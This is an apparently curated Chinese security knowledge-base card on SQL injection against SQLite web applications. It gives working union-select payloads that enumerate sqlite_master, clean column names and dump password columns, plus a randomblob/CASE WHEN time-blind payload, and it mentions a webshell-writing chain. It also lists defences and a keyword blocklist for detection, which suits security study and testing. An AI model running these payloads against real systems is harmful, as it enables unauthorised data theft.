---
id: web-generic-sqli-sqlite-metadata-enumeration-randomblob-timeblind
title: SQLite 注入数据提取：sqlite_master 的 sql 列即建表语句、group_concat/limit 与 replace 链清洗列名，无 sleep/if 时用 randomblob+CASE 造时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: sqlite-metadata-enumeration-randomblob-case-timeblind
tags:
- sqli
- sqlite
- union-based
- blind-sqli
- time-based
- sqlite-master
- group-concat
- randomblob
- php
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V964
  verified_at: '2026-11-18T08:22:56+08:00'
  notes: 已对照原文全文与 18 张图核对：order by 3/4 报错措辞（图06 should be between 1 and 3）、sqlite_version()=3.11.0（图08）、sqlite_master sql 列回显（图09）、replace 链清洗列名输出 id INT ~~ name char(50) ~~ passwd cahr(50)（图10）、group_concat/limit 说明（原文/图12）、randomblob(1000000000)+CASE WHEN 延时约 6s（原文）、mid/left 不存在等均一致。修正：alias sqlite3_version()→sqlite_version()；一句话结论笔误“堆叠多个全零”→“多个列名”。ATTACH 写 shell 段确与既有卡重复，作者 skip 合理。通用场景无组件受影响版本，affected_versions 为空正确。未验证点：未重放原文 demo。
url: /docs/web/generic/sqli/web-generic-sqli-sqlite-metadata-enumeration-randomblob-timeblind/
draft: false
kb_aliases:
- sqlite_master 枚举
- SQLite 盲注 randomblob
- sqlite_version()
- group_concat 表名
- replace 链提取列名
- SQLite union 注入
---

## 一句话结论

SQLite 注入后不必猜表结构：`sqlite_master` 的 `sql` 列保存每条建表语句原文，`union select 1,2,sql from sqlite_master where type='table'` 一次就能拿到表名与列定义；多行输出用 `group_concat` 或 `limit/offset` 拼接翻页，列名可用多层 `replace(substr(sql,instr(sql,'(')+1),...)` 清洗掉类型关键字后直接读出，多个列名之间则用 `replace(...,',','~~')` 分隔；SQLite 没有 `sleep()`/`if()`，用 `randomblob(N)` 制造大块随机数据、以 `CASE WHEN 条件 THEN randomblob(1000000000) ELSE 0 END` 构造条件延时，即可做时间盲注。

## 原理

- **元数据位置**：SQLite 每个数据库文件自带 `sqlite_master(type,name,tbl_name,rootpage,sql)` 系统表；建表时执行的原始 `CREATE TABLE ...` 语句被完整保存在 `sql` 列。因此在注入点读取 `sqlite_master` 等价于让应用把数据库 schema 告诉你，`select sql from sqlite_master where type='table' and name='user_data'` 即可同时得到表名与列名。
- **列数探测**：`order by N` 按第 N 列排序，超出结果列数时 SQLite 报 `1st ORDER BY term out of range - should be between 1 and 3`（原文 3 列时报错给出 1..3），据此确定 union 列数，再用 `0' union select 1,2,3;` 占位回显。
- **多行输出**：Web 回显一般只显示第一条或单列，多个表名/多行数据用 `group_concat(col)` 合并成一行；或 `limit N offset M` 分页（`limit` 取 N 行后由 `offset` 丢弃前 M 行）。
- **列名清洗**：`sql` 列是整段建表语句，直接回显包含类型、约束等噪声。原文用 `substr(sql,instr(sql,'(')+1)` 从第一个左括号后截取列定义，再用 `instr(...,'\`')` 找到反引号包裹的列名位置，最后串联多层 `replace(...,'TEXT','')`、`'INTEGER'`、`'PRIMARY KEY'`、`'NOT NULL'` 等去掉关键字，并把逗号替换成 `~~` 作为分隔符，得到接近纯列名的字符串。
- **时间盲注**：SQLite 没有 `sleep()`，但 `randomblob(N)` 返回 N 字节伪随机 BLOB，N 很大时消耗明显；也没有 `if()`，用 `CASE WHEN 条件 THEN randomblob(1000000000) ELSE 0 END` 表示条件为真才生成大 BLOB。把该表达式放进 `and 1=(...)`，页面响应时间差即布尔 oracle。`substr`/`length` 均可用，但 `mid`/`left` 不存在。

## 触发条件

- 应用使用 SQLite（PHP PDO、Python sqlite3 等）且把用户输入拼进 SQL。
- union 注入要求有回显位且当前语句返回列数已知；盲注要求存在布尔差异或可测的响应时间差，且数据库允许调用 `randomblob`（默认可用）。
- 查询接口无参数化、无 WAF 拦截 `union`/`sqlite_master`/`randomblob`，或过滤可被大小写/注释/编码绕过。

## 利用步骤

1. 闭合原查询：`1'` 制造语法错误/异常确认单引号上下文，`1';` 观察是否可堆叠（query 与 exec 行为不同）。
2. `1' order by 3;` / `1' order by 4;` 根据报错确定列数（原文 3 列）。
3. `0' union select 1,2,3;` 确认回显位；`0' union select 1,2,sqlite_version();` 取版本（原文服务器为 3.11.0）。
4. `0' union select 1,2,sql from sqlite_master where type='table';` 读建表语句；多表时用 `group_concat(tbl_name)` 或 `limit ... offset ...`。
5. 列名噪声大时，用 `replace` 链清洗 `sql` 列（见 PoC），把类型关键字与反引号去掉。
6. 已拿到表名/列名后，`0' union select id,name,passwd from user_data;` 或 `group_concat(passwd)` 直接读数据。
7. 无回显时改用布尔盲注（`length()`/`substr()`）或时间盲注：`and 1=(case when(substr(sqlite_version(),1,1)='3') then randomblob(1000000000) else 0 end)`，按响应时间二分逐字符提取。

## PoC

列数、版本、表结构：

```sql
1' order by 3; -- 正常
1' order by 4; -- 1st ORDER BY term out of range - should be between 1 and 3
0' union select 1,2,sqlite_version();
0' union select 1,2,sql from sqlite_master where type='table';
0' union select 1,2,group_concat(tbl_name) from sqlite_master where type='table' and tbl_name not like 'sqlite_%' --;
0' union select 1,2,tbl_name from sqlite_master where type='table' and tbl_name not like 'sqlite_%' limit 2 offset 1 --;
```

清洗列名（原文对 `user_data` 的实测返回类似 `id INT ~~ name char(50) ~~ passwd cahr(50) )`）：

```sql
0' union select 1,2,replace(replace(replace(replace(replace(replace(replace(replace(replace(replace(substr((substr(sql,instr(sql,'(')+1)),instr((substr(sql,instr(sql,'(')+1)),'`')),"TEXT",''),"INTEGER",''),"AUTOINCREMENT",''),"PRIMARY KEY",''),"UNIQUE",''),"NUMERIC",''),"REAL",''),"BLOB",''),"NOT NULL",''),",",'~~') from sqlite_master where type='table' and name='user_data' --;
```

取数据：

```sql
0' union select id,name,passwd from user_data;
0' union select 1,2,group_concat(passwd) from user_data;
```

时间盲注（无 sleep/if）：

```sql
select * from test where id=1 and 1=(case when(substr(sqlite_version(),1,1)='3') then randomblob(1000000000) else 0 end);
```

## 变体与关联

- **有过滤的 SQLite 注入**：空格用 `%09`/`%0a` 代替、逗号用 JOIN 子查询替代、`select` 用 `VALUES` 替代，可参考库内对应 SQLite 绕过卡；本卡侧重拿到注入点后的 schema/数据提取流程。
- **写文件链**：若同时可控堆叠语句且 Web 目录可写，SQLite 可 `ATTACH DATABASE` 在 Web 根目录建库文件并写入 PHP 代码执行（见库内 ATTACH DATABASE 写 WebShell 卡），与本卡的数据读取链并列。
- **其他数据库对照**：MySQL 的 `information_schema`、PostgreSQL 的 `pg_catalog` 是等价元数据面；SQLite 没有 `sleep()`/`if()`，需用 `randomblob`+`CASE` 或重查询（如 `LIKE` 大随机串）制造延时。

## 检测与防御

- 全部 SQL 使用参数化查询；无法参数化的标识符（表名/列名/排序字段）必须白名单映射，不能拼接。
- WAF/应用层拦截 `sqlite_master`、`union select`、`randomblob`、`case when` 等高危模式，并限制单次查询复杂度与执行时间；SQLite 可通过 `sqlite3_limit`/授权回调限制 `randomblob` 等资源型函数。
- 监控响应时间异常、同一参数的高频变化请求与异常 SQL 报错；生产环境关闭详细数据库错误回显。
- 数据库文件权限最小化，Web 目录不可写，防止数据读取链升级为写文件 RCE。

## 备注

- 原文前半部分为 SQLite 基础与注入总结，union/盲注 payload 均在自带 PHP+PDO 演示环境（sqlite3 3.11.0 / 客户端 3.28.0）复现；本卡只蒸馏注入后的数据提取手法，未包含原文后半的 SQLManager CTF 题（另卡处理）与 ATTACH DATABASE 写 shell（库内已有卡片）。
